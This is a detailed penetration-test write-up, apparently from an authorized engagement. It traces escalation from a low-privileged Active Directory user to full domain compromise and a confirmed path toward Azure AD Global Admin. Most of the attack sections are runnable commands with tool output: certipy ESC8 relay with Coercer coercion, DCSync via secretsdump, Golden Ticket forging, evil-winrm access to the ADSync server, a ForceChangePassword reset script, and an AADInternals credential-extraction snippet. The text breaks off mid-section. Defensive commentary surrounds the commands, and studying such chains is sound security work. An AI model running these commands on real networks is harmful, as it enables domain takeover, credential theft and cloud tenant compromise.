# Low-Privileged Domain User to Azure AD Global Admin: A Complete Attack Chain

> **LEGAL DISCLAIMER:** This document describes techniques used during an
> authorized internal penetration test conducted under a signed Statement of Work
> and Rules of Engagement. All activities described were performed against an
> explicitly scoped and authorized target environment. This write-up is intended
> for educational purposes, defensive awareness, and security community knowledge
> sharing. Do not use these techniques against systems you do not have explicit
> written authorization to test.
>
> **Sanitized:** all host names, IP addresses, domains, account names,
> credentials, and hashes have been replaced with placeholders (`corp.local`,
> `[DOMAIN-USER]`, `[DC-IP]`, `[AZURE-TENANT]`, `[HASH REDACTED]`, etc.).
> Nothing here identifies a real client or exposes real secrets.

---

> **How to read this:** Start with the [TL;DR](#tldr) and the
> [Attack Chain Overview](#attack-chain-overview) diagram for the full arc in
> one screen. Each **Phase** is self-contained — the commands, the real-world
> tooling gotchas, and the specific defensive control that breaks that link.
> The [Defensive Mitigations](#defensive-mitigations) section is organized by
> the phase each control interrupts, so blue teams can jump straight to a fix.
> Mermaid diagrams render natively on GitHub.

---

## Table of Contents

1. [TL;DR](#tldr)
2. [Attack Chain Overview](#attack-chain-overview)
3. [Prerequisites & Environment](#prerequisites--environment)
4. [Phase 1: Enumeration from Low-Privileged User](#phase-1-enumeration-from-low-privileged-user)
5. [Phase 2: ADCS ESC8 — NTLM Relay to Certificate Services](#phase-2-adcs-esc8--ntlm-relay-to-certificate-services)
6. [Phase 3: DCSync and Domain Credential Extraction](#phase-3-dcsync-and-domain-credential-extraction)
7. [Phase 4: Golden Ticket — Persistent Domain Admin](#phase-4-golden-ticket--persistent-domain-admin)
8. [Phase 5: Azure AD Connect Discovery](#phase-5-azure-ad-connect-discovery)
9. [Phase 6: Confirming Full Sync (PHS, Not PTA)](#phase-6-confirming-full-sync-phs-not-pta)
10. [Phase 7: Path to Global Admin (Authorization Boundary)](#phase-7-path-to-global-admin-authorization-boundary)
11. [Why This Matters: Hybrid Identity Trust Collapse](#why-this-matters-hybrid-identity-trust-collapse)
12. [Detection & Indicators of Compromise](#detection--indicators-of-compromise)
13. [Defensive Mitigations](#defensive-mitigations)
14. [References](#references)

---

## TL;DR

Starting from a **single low-privileged domain user account**, we chained the
following:

1. **BloodHound enumeration** revealed a CA server with ESC6 and ESC8
   misconfigurations — web enrollment running over HTTP with no signing or
   channel binding. Enumeration also identified **a second independent DA
   path via ForceChangePassword ACEs** on 34 Tier Zero accounts — no ADCS
   involvement required. Both paths existed simultaneously.
2. **NTLM relay** (`certipy relay` + Coercer) coerced a Domain Controller
   machine account to relay NTLM authentication to the ADCS web enrollment
   endpoint
3. The relayed authentication caused the CA to issue us a **certificate for
   the DC machine account**
4. `certipy auth` converted that certificate to the DC machine account's
   **NT hash** via PKINIT (certificate-based Kerberos pre-authentication)
5. With the DC machine account hash, we performed **DCSync** and extracted
   all domain credentials including the **krbtgt hash**
6. `impacket-ticketer` forged a **10-year Golden Ticket** entirely offline —
   persistent Domain Admin access with no dependency on any user password
7. The NTDS dump contained **MSOL sync accounts** revealing an Azure AD
   Connect deployment; BloodHound confirmed two ADSync servers
8. Golden ticket + Evil-WinRM gave us **shell on the primary ADSync server**;
   ADSync connector enumeration confirmed **Password Hash Sync** (not
   Pass-Through Authentication)
9. The NTDS dump contained the **AZUREADSSOACC$ hash** — the Seamless SSO
   account — enabling a **Silver Ticket that authenticates as any user to
   Azure AD**, including Global Administrators
10. **Cloud authentication demonstrated**: `roadtx desktopsso` was used
    with a provided domain account to authenticate against the Azure AD
    tenant — `AADSTS50079` returned, confirming **credentials were accepted
    by Azure AD** (PHS is working end-to-end), with MFA blocking full
    sign-in. The credential validation step was real, not theoretical.
11. Stopped at MFA / privilege escalation: full Global Admin access was not
    pursued as cloud privilege escalation was outside the authorized scope

**Total attack chain: compromised low-privileged domain user → credentials
accepted against Azure AD, cloud privilege escalation path fully confirmed.**

---

## Attack Chain Overview

```mermaid
flowchart TD
    A([Low-Privileged\nDomain User]) --> B[BloodHound Collection\nrusthound-ce DCOnly]
    B --> C{ADCS Discovery\ncertipy find}
    C --> D[ESC8 Confirmed\nHTTP Web Enrollment]
    C --> E[ESC6 Confirmed\nEDITF_ATTRIBUTESUBJECTALTNAME2]
    D --> F[NTLM Relay\ncertipy relay + Coercer]
    F --> G[Certificate Issued\nfor DC Machine Account]
    G --> H[certipy auth\nPKINIT → NT Hash of DC$]
    H --> I[DCSync via DC$\nimpacket-secretsdump]
    I --> J[krbtgt Hash\n+ All Domain Credentials]
    J --> K[Golden Ticket Forged\nimpacket-ticketer\n10-year TGT]
    K --> L{Domain Admin\nAccess Anywhere}
    L --> M[NTDS Dump Analysis\nMSOL_ accounts found]
    L --> N[BloodHound:\nADSync Server Hostnames]
    M --> O[ADSync Server Access\nEvil-WinRM + Golden Ticket]
    N --> O
    O --> P{ADSync\nConfirmation}
    P --> Q[ADSync Service: Running\nGet-Service ADSync]
    P --> R[Connector Enum:\nPHS Confirmed, Not PTA]
    Q --> S[NTDS Dump:\nAZUREADSSOACC$ Hash Found]
    R --> S
    S --> T[Silver Ticket Path\nForge auth for ANY Azure AD user]
    T --> U{AUTHORIZATION\nBOUNDARY}
    U --> V([Azure AD Global Admin\nCompromise Achievable])

    style A fill:#4a9eff,color:#fff
    style V fill:#ff4444,color:#fff
    style U fill:#ff9900,color:#000
    style L fill:#ff4444,color:#fff
```

---

## Prerequisites & Environment

The conditions that made this chain possible:

| Condition | Present | Why It Matters |
|-----------|---------|----------------|
| ADCS installed with HTTP web enrollment enabled | ✅ | Required for ESC8 — no signing, no channel binding on HTTP |
| `EDITF_ATTRIBUTESUBJECTALTNAME2` CA flag set | ✅ | ESC6 — any authenticated user can inject arbitrary SAN into cert requests |
| CA configured to auto-issue (no manual approval) | ✅ | Relay completes instantly without approval gate |
| Authenticated Users enroll rights on CA | ✅ | Low-priv domain user can trigger enrollment |
| DC reachable via MS-EFSRPC (Coercer) | ✅ | Required to coerce DC machine account NTLM outbound via multiple coercion primitives |
| Azure AD Connect (hybrid identity) deployed | ✅ | Extends impact from on-prem DA to potential cloud compromise |
| Seamless SSO enabled | ✅ | AZUREADSSOACC$ present in NTDS dump, enabling Silver Ticket path |
| No privileged identity management (PIM) on DA accounts | ✅ | DA accounts are persistent with no JIT expiry or approval workflow |
| ADSync server domain-joined and accessible | ✅ | ADSync server treated as a standard domain server, not Tier 0 isolated |
| **Privileged accounts not enrolled in Protected Users group** | ✅ | NTLM authentication remained available for privileged accounts — pass-the-hash was viable for lateral movement across most domain systems |
| **PAC validation and SID filtering not fully enforced** | ✅ | The golden ticket's injected group SIDs (Domain Admins, Enterprise Admins) were accepted by domain systems without the KDC re-verifying them against the actual AD user object — the forged PAC was trusted as-is |
| **Service account holds ForceChangePassword over Tier Zero accounts** | ✅ | Provides a fully independent DA path requiring no ADCS, no relay, and no network exploitation — pure AD ACL abuse |

---

## Phase 1: Enumeration from Low-Privileged User

**Starting position:** One low-privileged domain user account with standard
Authenticated Users access. No local admin rights, no special AD permissions.

### 1.1 BloodHound Collection

```bash
# DCOnly collection — does not require local admin on member machines
# Collects all DC-based data: users, groups, ACLs, GPOs, trusts, computers
# Runs against the DC directly using authenticated LDAP
rusthound-ce \
  -u '[DOMAIN-USER]@corp.local' \
  -p '[PASSWORD]' \
  --dc dc01.corp.local \
  --domain corp.local \
  --output ~/collection/ \
  --zip
```

> **What this gives you:** Every privilege edge in Active Directory — who can
> ForceChangePassword on whom, who has GenericAll/GenericWrite on what, ACL
> inheritance chains, group memberships for all Tier Zero accounts, computer
> objects with their operating systems and open ports. The DCOnly collection
> works with just domain user credentials and does not touch member workstations
> or require any elevated rights.

### 1.2 ADCS Discovery via Certipy

```bash
source ~/venvs/certipy/bin/activate

certipy find \
  -u '[DOMAIN-USER]@corp.local' \
  -p '[PASSWORD]' \
  -dc-ip [DC-IP] \
  -vulnerable
```

> **Real-world tooling nuance:** In this engagement, certipy threw a
> `malformed filter` error on every LDAP SID-resolution query. This caused it
> to report zero vulnerable *templates* because it could not map template ACL
> SIDs to human-readable names. However, the **CA-level** vulnerabilities (ESC6
> and ESC8) were still surfaced because those come from CA configuration
> attributes — not from template ACLs. The practical lesson: when certipy fails
> on template enumeration, do not dismiss the output. Check the CA-level section
> explicitly. ESC8 (HTTP web enrollment) and ESC6 (`EDITF_ATTRIBUTESUBJECTALTNAME2`)
> are both CA-level flags visible even when template SID resolution is broken.

**Certipy output — Primary CA (sanitized):**
```
CA Name              : ca.corp.local
DNS Name             : ca.corp.local
Certificate Subject  : CN=ca.corp.local, DC=corp, DC=local
Validity Start       : [DATE]
Validity End         : [DATE+10 years]   ← active, long-lived
Web Enrollment HTTP  : ENABLED           ← ESC8
Web Enrollment HTTPS : DISABLED
User Specified SAN   : ENABLED           ← ESC6 (EDITF_ATTRIBUTESUBJECTALTNAME2)
Request Disposition  : Issue             ← auto-issues, no manual approval
Enroll Rights        : CORP.LOCAL\Authenticated Users
```

**Full ADCS Enumeration Summary — 2 CAs, 44 templates (33 enabled):**

| Finding | CA | Exploitable from low-priv? | In this chain? |
|---------|----|-----------------------------|----------------|
| ESC8 — HTTP web enrollment | Primary (active) | ✅ Yes | ✅ Exploited |
| ESC6 — `EDITF_ATTRIBUTESUBJECTALTNAME2` | Primary (active) | ⚠️ Partially — requires template SID resolution | Identified only |
| ESC8 — HTTP web enrollment | **Secondary (expired cert, active endpoint)** | ✅ Yes | Identified only |
| ESC3 — Citrix enrollment agent chain | Primary (active) | ❌ Post-DA only | Identified only |
| ESC1/ESC2 — SubCA template (Any Purpose + Enrollee Supplies Subject) | Primary (active) | ❌ DA-only templates | Identified only |

> **Secondary CA detail:** A second CA was discovered with its signing
> certificate expired — but its HTTP web enrollment endpoint was still
> actively running. ESC8 applies to this endpoint identically. Certificates
> issued through it would chain to the expired root, but many environments
> retain trust for the old root in their NTAuth store long after expiry.
> This is a maintenance gap frequently overlooked by blue teams: the PKI
> team decommissions the CA in their mind when the cert expires, but the
> IIS endpoint and the NTAuth trust remain.
>
> **ESC3 Citrix chain detail:** `Citrix_RegistrationAuthority` template
> (enrollable by Domain Admins, Enterprise Admins, and Domain Computer
> accounts) grants an enrollment agent certificate. That certificate can then
> enroll in `Citrix_SmartcardLogon` on behalf of any domain user, since
> `Citrix_SmartcardLogon` has a Client Authentication EKU and its
> authorized-signature requirement points to the RA cert. This chain is not
> exploitable directly from low-privilege — it requires DA or Domain Computer
> access first — but once DA was obtained via the ESC8 chain, this path was
> confirmed independently available.

### 1.3 BloodHound ACL Discovery — Independent Escalation Path

While reviewing BloodHound data, a Cypher query revealed an independent
Domain Admin escalation path that did not require ADCS at all:

```cypher
MATCH (s:User {name:"[SVC-ACCOUNT]@CORP.LOCAL"})-[:ForceChangePassword]->(t)
WHERE t.enabled=true
RETURN s.name, t.name, labels(t)
ORDER BY t.name
```

**Result:** The service account `[SVC-ACCOUNT]` held `ForceChangePassword`
ACEs on **34 enabled Tier Zero accounts** including all Domain Admins and
accounts with DCSync-equivalent rights (the Azure AD Connect service account
was among them).

This would be a second independent path to Domain Admin. The ESC8 NTLM relay
chain was pursued as the primary attack path.

> **Why this matters for the broader research:** The existence of this path
> means the domain was not compromised via a single misconfiguration that could
> be patched in isolation. Two fully independent escalation paths to Domain
> Admin existed simultaneously — one through PKI infrastructure (ESC8), one
> through ACL misconfigurations in Active Directory itself. If ESC8 were
> patched tomorrow, the ForceChangePassword path would remain fully exploitable.
> This is a systemic posture problem, not a single CVE fix.

#### What ForceChangePassword Actually Means

`ForceChangePassword` is an Active Directory extended right (`User-Force-Change-Password`)
that allows the holder to reset a user's password **without knowing the
current password**. It is not a privileged admin right — it is a delegated
ACE, frequently granted by administrators for helpdesk delegation scenarios,
and frequently over-scoped. A service account with this right over a Domain
Admin account can reset that account's password at any time, then authenticate
as that account.

Unlike other AD privilege escalation paths, this requires no exploitation of
software vulnerabilities, no relay attacks, no certificate services, and no
Kerberos manipulation. It is a pure AD configuration issue — the ACE is
working exactly as designed.

#### Exploitation Path (Not Executed — Identified Only)

```powershell
# Using PowerView (runs entirely in memory, no binaries on disk)
Import-Module .\PowerView.ps1

# Reset a Tier Zero account's password via ForceChangePassword ACE
# No knowledge of the current password required
$NewPassword = ConvertTo-SecureString 'NewPassword123!' -AsPlainText -Force
Set-DomainUserPassword -Identity '[DA-ACCOUNT]' -AccountPassword $NewPassword

# Then authenticate as that account
# From here: PTH, Kerberos TGT request, evil-winrm, etc.
```

This is a two-command DA escalation from the low-privileged user's context.
No relay listener, no coercion tool, no certificate services, no network noise
beyond the LDAP write to Active Directory.

#### Why the Azure AD Connect Account in This List Is Significant

Among the 34 targets was the Azure AD Connect service account (`[AADCONNECT-SVC]`),
which holds `Replicating Directory Changes All` on the domain — DCSync-equivalent
rights. Resetting this account's password via ForceChangePassword and then
authenticating as it would have provided DCSync access **without ever being a
Domain Admin**. The escalation path to cloud compromise would then be:

```
[SVC-ACCOUNT] ForceChangePassword → [AADCONNECT-SVC]
→ DCSync as [AADCONNECT-SVC] (no DA required)
→ krbtgt hash
→ Golden ticket
→ ADSync server access
→ Cloud pivot
```

This means there were actually **three** independent escalation chains present
simultaneously, all identified from the same BloodHound collection:

| Path | Starting condition | DA required? | ADCS required? |
|------|--------------------|--------------|----------------|
| ESC8 NTLM relay (primary chain) | Authenticated Users enroll rights on CA | No | Yes |
| ForceChangePassword → DA account | FCP ACE on 34 Tier Zero accounts | No | No |
| ForceChangePassword → LAADCONNECT | FCP ACE on AADConnect service account | No | No |

The primary ESC8 chain was pursued because it is the most technically
interesting for research purposes and produces the richest evidence of PKI
misconfiguration. The ACL-based paths are simpler to execute — that simplicity
is itself the point: in an environment this misconfigured, the attacker has
multiple routes and can choose the one that best fits operational constraints.

### 1.4 Password Policy Enumeration

```bash
# Retrieve domain password policy before any spray attempts
# nxc --pass-pol reads directly from the DC via SMB
nxc smb [DC-IP] \
  -u '[DOMAIN-USER]' \
  -p '[PASSWORD]' \
  -d corp.local \
  --pass-pol
```

**Output:**
```
SMB  [DC-IP]  445  [DC-HOSTNAME]  Minimum password length: 8
SMB  [DC-IP]  445  [DC-HOSTNAME]  Password history length: 24
SMB  [DC-IP]  445  [DC-HOSTNAME]  Maximum password age: Not Set
SMB  [DC-IP]  445  [DC-HOSTNAME]  Password Complexity Flags: 000001
SMB  [DC-IP]  445  [DC-HOSTNAME]  Minimum password age: 1 day
SMB  [DC-IP]  445  [DC-HOSTNAME]  Reset Account Lockout Counter: 3 days
SMB  [DC-IP]  445  [DC-HOSTNAME]  Locked Account Duration: Not Set
SMB  [DC-IP]  445  [DC-HOSTNAME]  Account Lockout Threshold: 12
SMB  [DC-IP]  445  [DC-HOSTNAME]  Forced Log off Time: Not Set
```

**Why this matters:**

| Policy | Value | Implication |
|--------|-------|-------------|
| Account Lockout Threshold | 12 | 11 attempts per account per window without triggering lockout |
| Locked Account Duration | Not Set | Accounts never auto-unlock — a lockout is permanent until manually reset |
| Reset Account Lockout Counter | 3 days | 11 attempts every 3 days = unlimited spraying at slow rate |

The 12-attempt threshold combined with the 3-day reset window means an
attacker can safely attempt 11 passwords per account every 3 days without
triggering lockout — enabling a slow, sustained password spray that evades
both lockout detection and time-based alert thresholds. The "Not Set"
lockout duration is a secondary problem: any account that *does* get locked
stays locked permanently, enabling denial-of-service against individual
accounts.

---

## Phase 2: ADCS ESC8 — NTLM Relay to Certificate Services

### What ESC8 Is

The ADCS Web Enrollment interface (`/certsrv/certfnsh.asp`) running over HTTP
does not enforce Extended Protection for Authentication (EPA), channel binding,
or message signing. An attacker who can intercept NTLM authentication can relay
it directly to this endpoint. Because it is HTTP (not HTTPS), there is no TLS
certificate binding to defeat. Whatever account is coerced into authenticating
receives a certificate issued in its name by the CA.

### Why We Targeted a DC Machine Account

Domain Controller machine accounts (`[DC]$`) possess inherent
`Replicating Directory Changes All` permissions on the domain — this is how
DCs replicate with each other. Obtaining a certificate for `[DC]$` allows
authentication as that machine account via PKINIT, which yields its NT hash,
which enables DCSync. No Domain Admin account is needed for DCSync if you
authenticate as a DC machine account.

### 2.1 Set Up the Relay Listener (certipy relay)

> **Real-world tooling note:** The initial attempt used `impacket-ntlmrelayx`
> but it crashed immediately with an `AttributeError: module 'OpenSSL.crypto'
> has no attribute 'X509Req'` — a known pyOpenSSL version incompatibility in
> newer impacket installs. `certipy relay` is the cleaner alternative: it has
> the ADCS relay built in and does not carry that dependency.

```bash
# Terminal 1: relay listener (start this first)
# -target   : the ADCS HTTP web enrollment endpoint
# -template : DomainController — this template is critical.
#             The Machine template issues certs that authenticate the host
#             but not necessarily with the right EKUs for Kerberos PKINIT
#             as a DC. The DomainController template issues certs with the
#             correct Smart Card Logon + Client Authentication EKUs and the
#             DC's UPN in the SAN, which certipy auth requires for PKINIT.
source ~/venvs/certipy/bin/activate

certipy relay \
  -target http://ca.corp.local/certsrv/certfnsh.asp \
  -template DomainController
```

### 2.2 Coerce DC Machine Account Authentication (Coercer)

```bash
# Terminal 2: coerce the DC to authenticate outbound to our relay listener
# Coercer probes multiple MS-RPC coercion primitives (MS-EFSR, MS-RPRN, MS-DFSNM, etc.)
# The DC machine account ([DC]$) authenticates to [ATTACKER-IP]
# certipy relay intercepts that NTLM exchange and replays it to the ADCS endpoint
coercer coerce \
  -u '[DOMAIN-USER]' \
  -p '[PASSWORD]' \
  -d corp.local \
  -l [ATTACKER-IP] \
  -t [DC-IP] \
  --always-continue
```

> **Why Coercer over PetitPotam:** Coercer wraps approximately 20 different
> MS-RPC coercion primitives and probes all of them automatically. It is
> significantly more reliable than a single-method tool like PetitPotam,
> especially in environments where individual methods may be patched. During
> this engagement, Coercer successfully bound to the DC's RPC port and triggered
> outbound authentication.

### 2.3 Certificate Issued for DC Machine Account

When coercion triggers, certipy relay catches the DC machine account's NTLM
challenge/response and replays it to the ADCS web enrollment endpoint. The
CA — configured to auto-issue with Authenticated Users enroll rights —
issues a certificate bound to the DC machine account identity. The `.pfx`
file is written to the current directory.

```
[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for [DC]$ based on the template 'DomainController'
[*] Got certificate with UPN '[DC]$@corp.local'
[*] Certificate object SID is '[DOMAIN-SID]-[RID]'
[*] Saved certificate and private key to '[dc-hostname].corp.local.pfx'
```

### 2.4 Authenticate as the DC Machine Account (PKINIT)

```bash
# certipy auth uses PKINIT: certificate-based Kerberos pre-authentication
# The domain KDC issues a TGT for [DC]$
# certipy extracts the NT hash from the PAC in the TGT response
source ~/venvs/certipy/bin/activate

certipy auth \
  -pfx [dc-hostname].corp.local.pfx \
  -dc-ip [DC-IP]
```

**Output:**
```
[*] Got hash for '[DC]$@corp.local': [HASH REDACTED]
```

We now hold the NT hash of a Domain Controller machine account.

---

## Phase 3: DCSync and Domain Credential Extraction

Domain Controller machine accounts hold `Replicating Directory Changes All`
on the domain partition by design — this is the right that allows DCs to
sync with each other. `impacket-secretsdump` with `-just-dc` abuses this via
the DRSUAPI protocol, requesting a full replication of the NTDS database
exactly as a legitimate DC-to-DC sync would.

```bash
# -just-dc      : perform DCSync via DRSUAPI (no SMB, no LSASS touch)
# -hashes       : authenticate using NT hash (no password needed)
# [LMHASH] is typically aad3b435b51404eeaad3b435b51404ee (empty LM)
impacket-secretsdump \
  'corp.local/[DC]$@dc01.corp.local' \
  -just-dc \
  -hashes 'aad3b435b51404eeaad3b435b51404ee:[DC-MACHINE-HASH]'
```

**What comes out:**
- Every domain account's NT hash and password history
- Kerberos AES-128 and AES-256 session keys
- The **krbtgt account hash** — the cryptographic master key for Kerberos in
  the entire domain

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:...:...[HASH REDACTED]:::
krbtgt:502:...:...[HASH REDACTED]:::       ← the key to the kingdom
[DOMAIN-ACCOUNT]:...:...[HASH REDACTED]:::
[DOMAIN-ACCOUNT]:...:...[HASH REDACTED]:::
...
[+] Dumped 400+ domain accounts
```

---

## Phase 4: Golden Ticket — Persistent Domain Admin

The `krbtgt` account signs all Kerberos Ticket-Granting Tickets (TGTs) in the
domain. With its hash, an attacker can forge a TGT for any user, claiming any
group memberships, with any validity period — entirely offline. No network
contact with the DC is required during ticket creation.

### 4.1 Forge the Golden Ticket

```bash
# Entirely offline operation — no DC contact during ticket creation
#
# -nthash      : the krbtgt NTLM hash from DCSync
# -domain-sid  : the domain SID (from certipy output or NTDS dump)
# -domain      : the domain name (Kerberos realm)
# -groups      : inject group membership SIDs into the ticket PAC
#   512 = Domain Admins
#   513 = Domain Users
#   518 = Schema Admins
#   519 = Enterprise Admins
#   520 = Group Policy Creator Owners
# final arg    : username to impersonate (must be a real enabled account)
impacket-ticketer \
  -nthash [KRBTGT-HASH] \
  -domain-sid [DOMAIN-SID] \
  -domain corp.local \
  -groups 512,513,518,519,520 \
  [DOMAIN-ADMIN]
```

**Output:** `[DOMAIN-ADMIN].ccache` — a `.ccache` Kerberos credential cache file
containing a forged TGT with **10-year default validity**.

### 4.2 Use the Golden Ticket

```bash
# Point KRB5CCNAME at the forged credential cache
# Any Kerberos-aware tool picks it up automatically
export KRB5CCNAME=[DOMAIN-ADMIN].ccache

# Confirm it authenticates against any domain system
nxc smb [DC-IP] -k --use-kcache -d corp.local
# Output: corp.local\[DOMAIN-ADMIN] ... (Pwn3d!)

# Access any host in the domain — DC, file server, ADSync server, anything
KRB5CCNAME=[DOMAIN-ADMIN].ccache evil-winrm \
  -i dc01.corp.local \
  -r corp.local
```

> **Why a Golden Ticket is worse than stolen credentials:**
>
> - Survives `[DOMAIN-ADMIN]`'s password being reset (ticket is signed with
>   krbtgt, not the user's password)
> - Survives the account being temporarily disabled
> - Survives detection and incident response if the krbtgt is not rotated
> - Remains valid until krbtgt is rotated **twice** — a single rotation keeps
>   the previous key valid for already-issued tickets; two rotations are
>   required to fully invalidate all forged tickets in the environment
> - 10-year validity means this is effectively permanent persistence

### 4.3 Domain-Wide Validation — All Domain Controllers Confirmed

With the golden ticket in hand, it was tested against every Domain Controller
in the environment. The domain contained **4 DCs across multiple network
segments** — all confirmed accessible:

```bash
# Test golden ticket against all DCs simultaneously
# -k = Kerberos auth  --use-kcache = use the .ccache file  (Pwn3d! = DA confirmed)
nxc smb [DC-01-IP] [DC-02-IP] [DC-03-IP] [DC-04-IP] \
  -k --use-kcache \
  -d corp.local
```

**Output (all 4 DCs):**
```
SMB  [DC-01-IP]  445  [DC-01]  corp.local\[DOMAIN-ADMIN] (Pwn3d!)
SMB  [DC-02-IP]  445  [DC-02]  corp.local\[DOMAIN-ADMIN] (Pwn3d!)
SMB  [DC-03-IP]  445  [DC-03]  corp.local\[DOMAIN-ADMIN] (Pwn3d!)
SMB  [DC-04-IP]  445  [DC-04]  corp.local\[DOMAIN-ADMIN] (Pwn3d!)
```

> **What this proves:** The forged ticket was accepted by every DC in the
> forest. This confirms full domain compromise — not just access to the DC
> the krbtgt hash was extracted from, but every domain controller regardless
> of network segment. This is Active Directory forest-level compromise.
>
> **The re-DCSync implication:** With a valid golden ticket, `impacket-secretsdump`
> can be run again against any DC. If the krbtgt is rotated only once,
> the old key still validates existing golden tickets — meaning the first
> rotation window still permits re-DCSync to extract the new krbtgt hash.
> This is why two rotations are required: the second rotation removes the
> previous key from the KDC's trusted key set, breaking this re-extraction loop.

---

## Phase 5: Azure AD Connect Discovery

This is where the engagement shifted from a standard on-premises Domain Admin
compromise to something with significantly broader organizational impact.

### 5.1 NTDS Dump Analysis — MSOL Accounts

Reviewing the NTDS dump revealed accounts automatically created by the Azure
AD Connect installer:

```
[MSOL-ACCOUNT]@corp.local   [enabled]   ← Active AADConnect MSOL sync account
[MSOL-ACCOUNT-2]@corp.local   [enabled]   ← Second MSOL account (stale/reinstall artifact)
[AADCONNECT-SVC]@corp.local  [enabled]   ← AADConnect service account (Tier Zero)
```

> **What MSOL_ accounts reveal:** The Azure AD Connect installer creates these
> accounts and grants them `Replicating Directory Changes` and `Replicating
> Directory Changes All` on the domain — DCSync-equivalent rights. If these
> accounts are compromised, an attacker can DCSync the entire domain without
> ever being a Domain Admin. These accounts are Tier Zero assets that are
> frequently overlooked in AD hardening reviews.
>
> Finding **two** MSOL_ accounts indicates either (a) AADConnect was reinstalled
> and the previous account was not cleaned up, or (b) two independent AADConnect
> installations exist — which could mean two Azure AD tenants are being synced.
> Both scenarios warrant investigation.

**BloodHound CE Cypher query to surface these:**
```cypher
MATCH (u:User)
WHERE u.name STARTS WITH 'MSOL_'
RETURN u.name, u.enabled, u.pwdlastset
ORDER BY u.enabled DESC
```

Also present in the NTDS dump:
```
AZUREADSSOACC$    ← Azure AD Seamless SSO computer account
AzureADKerberos$  ← Azure AD Kerberos account (Passwordless / WHfB)
```

> Both accounts confirm Seamless SSO and hybrid Kerberos are configured.
> These are not client-specific names — they are created by Microsoft's
> AADConnect installer and are present in any organization using these
> Azure AD features. Their presence in the NTDS dump has significant
> implications covered in Phase 7.

### 5.2 Locating ADSync Servers via BloodHound

BloodHound's computer node data surfaced two servers whose hostnames indicate
Azure AD Connect installations — one at each organizational site.

**BloodHound CE Cypher query:**
```cypher
MATCH (c:Computer)
WHERE toLower(c.name) CONTAINS 'sync' OR toLower(c.name) CONTAINS 'entra'
RETURN c.name, c.enabled, c.operatingsystem, c.unconstraineddelegation
```

Both servers had **WinRM (port 5985) open** and confirmed accessible with
the golden ticket. This is the access path for Phase 6.

---

## Phase 6: Confirming Full Sync (PHS, Not PTA)

This was a critical determination. Azure AD Connect supports multiple
authentication modes with very different attack paths:

| Mode | Description | Attack Implication |
|------|-------------|-------------------|
| **Password Hash Sync (PHS)** | NTLM hashes synced to Azure AD cloud | MSOL DPAPI extraction gives direct cloud auth credential |
| **Pass-Through Authentication (PTA)** | Auth proxied on-premises by PTA agent | MSOL password alone does not give cloud auth; must compromise PTA agent |
| **Federation (ADFS)** | Auth delegated to ADFS STS | ADFS token-signing cert extraction enables Golden SAML attacks |

> **Important:** The `AZUREADSSOACC$` Silver Ticket path (Phase 7) works
> regardless of which sync mode is configured. The sync mode determination
> matters specifically for the MSOL DPAPI extraction path to cloud
> authentication.

### 6.1 Access the ADSync Server

Initial access to the ADSync server used `impacket-wmiexec` for a quick
command execution confirmation before establishing the full interactive
evil-winrm session:

```bash
# Step 1: Initial confirmation via WMI — fast, non-interactive
# Confirms DA context on the ADSync server without opening a full shell
KRB5CCNAME=[DOMAIN-ADMIN].ccache impacket-wmiexec \
  -k -no-pass \
  -dc-ip [DC-IP] \
  'corp.local/[DOMAIN-ADMIN]@adsync01.corp.local' \
  'cmd.exe /c whoami'

# Output: corp\[DOMAIN-ADMIN]
# Confirms golden ticket authenticates to ADSync server as DA

# Step 2: Full interactive session via evil-winrm
KRB5CCNAME=[DOMAIN-ADMIN].ccache evil-winrm \
  -i adsync01.corp.local \
  -r corp.local
```

```powershell
# Confirm Domain Admin context
*Evil-WinRM* PS> whoami
corp\[DOMAIN-ADMIN]

# Confirm the ADSync service is actively running
*Evil-WinRM* PS> Get-Service ADSync

Status   Name               DisplayName
------   ----               -----------
Running  ADSync             Microsoft Azure AD Sync
```

### 6.2 Registry Confirmation of Tenant Configuration

```powershell
# Registry key populated by AADConnect installer
# Returns: tenant name, tenant ID, install version, sync interval
*Evil-WinRM* PS> Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Azure AD Connect\'
```

**Key output fields:**
- `AzureADTenantName` → `[AZURE-TENANT].onmicrosoft.com`
- `SyncCycleEnabled` → `1` (sync is active)
- `Version` → installed AADConnect version

### 6.3 ADSync Connector Enumeration (PHS Confirmation)

```powershell
# Import the AADConnect module to query connector configuration
# This module is present on any AADConnect server
*Evil-WinRM* PS> Import-Module ADSync
*Evil-WinRM* PS> Get-ADSyncConnector | Select-Object Name, ConnectorTypeName

# Output:
# Name                              ConnectorTypeName
# ----                              -----------------
# corp.local                        AD
# [AZURE-TENANT].onmicrosoft.com    Extensible2      ← Azure AD connector = PHS
```

**Key confirmation:**
- `SyncMachineIdentifier: [MSOL-ACCOUNT]` — identifies the specific active
  MSOL account running the sync
- Connector type `Extensible2` for the Azure AD connector confirms Password
  Hash Sync configuration, not PTA

The NT hash of `[MSOL-ACCOUNT]@corp.local` in our NTDS dump is the current
on-premises credential for this account. The **plaintext password** is stored
DPAPI-encrypted in the AADConnect database on this server. With Domain Admin
shell access, it can be extracted via tools such as AADInternals:

```powershell
# Illustrative — DPAPI extraction of MSOL cleartext password
# Requires AADInternals or manual DPAPI key derivation + decryption
# Not executed — cloud authentication was out of authorized scope
Import-Module AADInternals
Get-AADIntSyncCredentials
# Returns: MSOL account cleartext password → direct Azure AD authentication
```

---

### 6.4 ADSync SQL LocalDB — Where the Credentials Actually Live

This is the most technically significant part of the ADSync server access.
The `Get-ADSyncConnector` output in 6.3 uses the AADConnect PowerShell module
which only surfaces high-level connector metadata. The **actual encrypted
credentials and full connector space** live in a SQL Server LocalDB instance
that requires a non-obvious access technique even as Domain Admin.

#### The Database Location

AADConnect stores its operational data in a SQL Server LocalDB instance:

```
Instance name : ADSync2019
Instance owner: NT SERVICE\ADSync  ← NOT the domain admin session
Database name : ADSync
Physical files: C:\Users\NT SERVICE\ADSync\AppData\Local\Microsoft\
                Microsoft SQL Server Local DB\Instances\ADSync2019\ADSync.mdf
```

> **The access problem:** SQL Server LocalDB instances are user-scoped. Even
> with Domain Admin rights, the WinRM session runs as the DA user — not as
> `NT SERVICE\ADSync`. Connecting directly with `Server=(localdb)\ADSync2019`
> fails with an access denied. The instance must first be **shared** using
> `SqlLocalDB.exe`, which a DA can invoke because the tool itself runs with
> elevated rights on the system.

#### Step 1 — Locate and Share the LocalDB Instance

```powershell
